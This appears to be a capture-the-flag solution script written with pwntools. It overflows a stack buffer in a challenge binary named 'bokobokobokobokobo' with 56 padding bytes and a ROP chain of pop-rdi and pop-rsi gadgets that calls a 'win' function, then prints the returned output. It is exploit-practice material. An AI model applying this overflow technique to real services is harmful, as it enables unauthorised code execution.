#!/usr/bin/env python3
from pwn import *

context.arch = "amd64"

HOST = args.HOST or "127.0.0.1"
PORT = int(args.PORT or 5000)

exe = context.binary = ELF("../dist/bokobokobokobokobo", checksec=False)

io = remote(HOST, PORT)

payload = flat(
    b"A" * 56,
    exe.sym["pop_rdi_ret"],
    0x626f6b6f626f6b6f,
    exe.sym["pop_rsi_ret"],
    0x626f6b6f626f6b6f,
    exe.sym["win"],
)

io.sendafter(b"rain shaman says:\n", payload)
io.recvuntil(b"bye\n")
print(io.recvline(timeout=3).decode(errors="replace").strip())
io.close()
